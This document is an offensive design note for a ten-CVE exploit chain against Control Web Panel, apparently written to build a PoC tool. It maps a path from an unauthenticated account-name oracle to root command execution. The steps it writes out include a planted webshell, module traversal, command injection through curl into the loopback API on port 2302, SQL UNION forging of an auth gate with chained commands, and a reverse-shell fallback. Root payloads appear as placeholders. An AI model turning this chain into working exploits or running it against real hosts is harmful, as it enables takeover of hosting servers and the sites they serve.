# CWP2SHELL — 10-CVE chain, dependency graph & candidate design

Source of truth: VulnCheck blog (Valentin Lobstein / Chocapikk, 2026-11-03) + 10 CVE records
(cvelistV5, VulnCheck CNA). No public PoC tool as of 2026-11-05.

## 1. Per-CVE inventory

| CVE | Class | Entry point | Precondition | Outcome primitive | Version window | CVSS v3.1 |
|---|---|---|---|---|---|---|
| 73696 | CWE-698 Execution After Redirect | `services/users/index.php` unauthenticated flow | none (network) | continue PHP execution past `Location:` | `<1.12` | 8.1 |
| 73695 | CWE-98 module-name traversal | `GET /<account>/index.php?module=<name>` | **valid account name** + 73696 | include arbitrary local `.php` as hosting uid | `<1.16` | 8.8 |
| 73697 | CWE-22/98 + CWE-78 | `modules/phpini_editor.php` `acc=update` / `acc=addlabelphpiniadv` | reach module (73695/73696) or any session | arbitrary file write + command exec as account | `<1.16` | 8.8 |
| 77876 | CWE-78 | `modules/protected_directory.php` `acc=deletedp` | same | command exec as account | `<1.16` | 8.8 |
| 77877 | CWE-306 | `127.0.0.1:2302` tokenless routes (`/restoredatabase/`, `/generaluser/`, `/last_access/`, `/valid_user/`, `/valid_token/`, `/user_panel_dashboard/`) | local reach | root API without token | `<1.29` | 7.8 |
| 77878 | CWE-78 | `/v1/restoredatabase/` | local reach (77877) | `shell_exec('mysql ... < '.$file)` as **root** | `<1.29` | 7.8 |
| 77879 | CWE-89 | `access_token()` gate | local reach | UNION-forge the auth gate | `<1.16` | 7.1 |
| 77880 | CWE-78 | `/v1/newpass/` | local reach + forged gate | `( echo $pass ) \| passwd $user` as **root** | `<1.16` | 7.8 |
| 77881 | CWE-89 | `/user_panel_dashboard/` (later `/valid_token/`) | local reach | blind DB read as MySQL root | `<1.29` | 5.5 |
| 104080 | CWE-78 | `/v1/valid_token/` | local reach | `grep -c '$user:' /etc/passwd` as **root** | `<1.29` | 7.8 |

## 2. Interconnection matrix

- 73696 --prerequisite--> 73695 (no exit() lets the file-scope `include_once` run pre-auth)
- 73695 --prerequisite--> 73697 (traversal lands the include in an attacker-chosen module)
- 73695 --prerequisite--> 77876 (same include, different module)
- 73697 / 77876 --outcome--> hosting-uid command exec = **local position** for the loopback API
- 77877 --prerequisite--> 77878, 77881, 104080 (ungated routes)
- 77879 --prerequisite--> 77880 (forges the gate on `/newpass/`)
- 77878 / 77880 / 104080 --terminal--> **root command exec**
- 77881 --terminal--> root DB read (not a shell: mysqld runs as OS `mysql`)
- alternative edges: 77878 (unauth) vs 77879→77880 (forged token) = two independent paths to root

## 3. Dependency graph

```
entry: GET /<account>/            (account oracle: 302 exists / 404 no)
  |
73696 missing exit()  ----+
  |                       |
73695 module traversal ---+--> include attacker-chosen module (as account uid)
                              |
             +----------------+----------------+
             |                                 |
   73697 phpini_editor                 77876 protected_directory
   (file write / shell_exec)            (shell_exec sed)
             |                                 |
             +-------- hosting-uid shell ------+
                              |
                    junction A: local position
                              |
             +----------------+----------------+
             |                                 |
   73695-planted webshell -> curl           (shell_exec directly)
             |                                 |
   77877 tokenless route  ---------------->  127.0.0.1:2302
             |                                 |
      +------+--------+                        |
      |               |                        |
   77878 root cmd   104080 root cmd     77879 forged gate
      |               |                        |
      |               |                    77880 /newpass root cmd
      +-------+-------+------------------------+
              |
        terminal: uid=0(root)
```

Junctions: (A) hosting-uid exec, (B) loopback reachability of 2302, (C) route gate state.

## 4. Chain candidates

### C1 — primary (VulnCheck in-band, lowest prerequisites)
1. `GET /<account>/` → 302 (oracle).
2. `POST /<account>/index.php?module=phpini_editor&acc=update` → write quote-free webshell to world-writable path.
3. `GET /<account>/index.php?module=<traversal>/tmp/.x&c=<cmd>` → in-band RCE as account.
4. From webshell: `curl -sk https://127.0.0.1:2302/v1/restoredatabase/ -d "file=/dev/null ; <root cmd> ; echo"` → uid=0.
Requests: 4 (+1 oracle). Noise: low. Needs: account name only.

### C2 — shortest (one-shot module sink)
1. `GET /<account>/` → 302.
2. `POST /<account>/index.php?module=phpini_editor&acc=addlabelphpiniadv` with `hfilename=x ; curl ...2302... ; echo` → root in one request (command chaining) or a blind `id > /tmp/proof`.
Requests: 2. Fails if the module sink is sanitized or 2302 unreachable → fallback to C1 step 3 for a reverse shell instead.

### C3 — alternative root edge (non-obvious: SQLi forges the gate instead of using an ungated route)
1/2 same as C2 (foothold).
3. `POST 127.0.0.1:2302/v1/newpass/` with `access_token=' UNION SELECT ... '2099-01-01 00:00:00' -- -` and `user=z;<cmd>;true` → root.
Rationale: works even when the tokenless routes are fixed but the gate query is not (1.16–1.23 window), and vice versa. Two independent root edges = fallback layering.

### C4 — blind file-drop (fallback when no in-band output)
`acc=addlabelphpiniadv` writes `id` output to a world-readable path, then reads it back through the traversal include or the planted webshell. For targets where the response body is filtered (WAF).

## 5. Residual checklist (NOT explored, and why)
- **ionCube decoding of a real CWP build** — the vendor build is not redistributable here and no public decoder ships with CWP; every code claim in this project is therefore marked *vendor-reprise*, not independently decoded.
- **Admin panel (2031/2087) surface** — out of the 10-CVE scope; blog states the admin dispatcher exits correctly.
- **External API on 2304** — mentioned in the 1.27 changelog, not part of this CVE set.
- **77881 exploitation method** — sample payload only; no per-bit extractor written (lowest CVSS, duplicate outcome of C3/C4 DB read).
- **Live target validation** — no authorized CWP host supplied.
